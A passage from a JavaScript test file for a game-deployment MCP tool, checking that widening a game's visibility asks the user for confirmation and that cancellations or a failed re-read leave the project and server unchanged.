  fs.writeFileSync(path.join(dir, "pending.txt"), "to commit\n");
  let listReads = 0;
  const { calls, handler } = router({
    ...updateRoutes("Private"),
    // Only the first read answers; a second read (the re-read after Run, if
    // it asked again) would fail, "sci-fi" would then stay as typed, and the
    // tags would differ from what the user confirmed (plan_mismatch).
    "GET /v1/verse-tag/tags": () => (++listReads === 1 ? json(200, { total: 1, tags: [{ id: 1, name: "Sci-Fi", usageCount: 9 }] }) : json(503, {})),
    "GET /v1/verse-tag/search": () => json(503, {}),
  });
  const host = confirmHostThat({ action: "accept", content: { choice: "Run" } });
  const real = deployInputSchema.parse({
    projectDir: dir,
    skipAttachCheck: true,
    ...NOTES,
    tags: ["sci-fi"],
    visibility: "Public",
    installCommand: "git this-subcommand-does-not-exist",
    stepTimeoutMs: 20000,
  });
  const res = await withEnvToken(() => withFetch(handler, () => runDeploy(real, dir, host)));
  assert.equal(host.asked.length, 1, "asked once");
  assert.notEqual(res.stage, "confirm", JSON.stringify(res).slice(0, 600));
  assert.ok(["checkpoint", "build"].includes(res.stage), `stopped at ${res.stage}: ${res.error}`);
  assert.equal(calls.filter((c) => c.key === "GET /v1/verse-tag/tags").length, 1, "the tag list is read once per call");
  assert.equal(calls.filter((c) => c.key === "GET /v1/verse/verseId").length, 2, "the game is read again after Run");
});

test("MCP: verse8_deploy is wired to the host — a widening deploy opens the host's prompt; cancel → stage confirm, nothing sent", async () => {
  const dir = makeProject();
  const { calls, handler } = router(updateRoutes("Private"));
  const server = createServer();
  const client = new Client({ name: "test-host", version: "0" }, { capabilities: { elicitation: { form: {} } } });
  const seen = [];
  client.setRequestHandler(ElicitRequestSchema, async (req) => {
    seen.push(req.params);
    return { action: "cancel" };
  });
  const [a, b] = InMemoryTransport.createLinkedPair();
  await Promise.all([server.connect(a), client.connect(b)]);
  try {
    const res = await withEnvToken(() =>
      withFetch(handler, async () => {
        const out = await client.callTool({ name: "verse8_deploy", arguments: { projectDir: dir, skipAttachCheck: true, ...NOTES, visibility: "Public" } });
        return JSON.parse(out.content[0].text);
      }),
    );
    assert.equal(seen.length, 1, "the host was asked");
    assert.match(seen[0].message, /Deploy this game so that more people can see it\? Game: "Live Game"/);
    assert.equal(seen[0].requestedSchema.properties.choice.enum[0], "Cancel");
    assert.equal(res.stage, "confirm", JSON.stringify(res));
    assert.equal(res.error, "user_cancelled");
    assert.deepEqual(calls.filter((c) => !c.key.startsWith("GET")), []);
  } finally {
    await client.close();
  }
});

test("runDeploy update Private → Public: the read after Run is rejected (401) → stage stays confirm, the failed step is named apart; no commit, no write", async () => {
  const dir = makeProject();
  let rejected = false;
  const { calls, handler } = router({
    "GET /v1/verse/verseId": () => (rejected ? json(401, { message: "Unauthorized" }) : json(200, { ...LIVE_GAME, visibility: "Private" })),
  });
  const host = {
    canAsk: true,
    ask: async () => {
      rejected = true;
      return { action: "accept", content: { choice: "Run" } };
    },
  };
  const real = deployInputSchema.parse({ projectDir: dir, skipAttachCheck: true, ...NOTES, visibility: "Public" });
  const res = await withEnvToken(() => withFetch(handler, () => runDeploy(real, dir, host)));
  assert.equal(res.ok, false, JSON.stringify(res));
  assert.equal(res.stage, "confirm", "the refusal happened at the confirmation");
  assert.equal(res.rereadStage, "resolve_mode", "the step of the second run that failed");
  assert.equal(res.error, "unauthorized");
  assert.equal(res.status, 401);
  assert.equal(res.afterConfirmation, true);
  assert.match(res.hint, /^Nothing was changed: the target could not be read again before the write/);
  assert.doesNotMatch(res.hint, /fresh preview/);
  assert.deepEqual(calls.filter((c) => !c.key.startsWith("GET")), []);
  assert.throws(() => execFileSync("git", ["rev-parse", "HEAD"], { cwd: dir, stdio: "pipe" }), "the checkpoint did not commit");
});
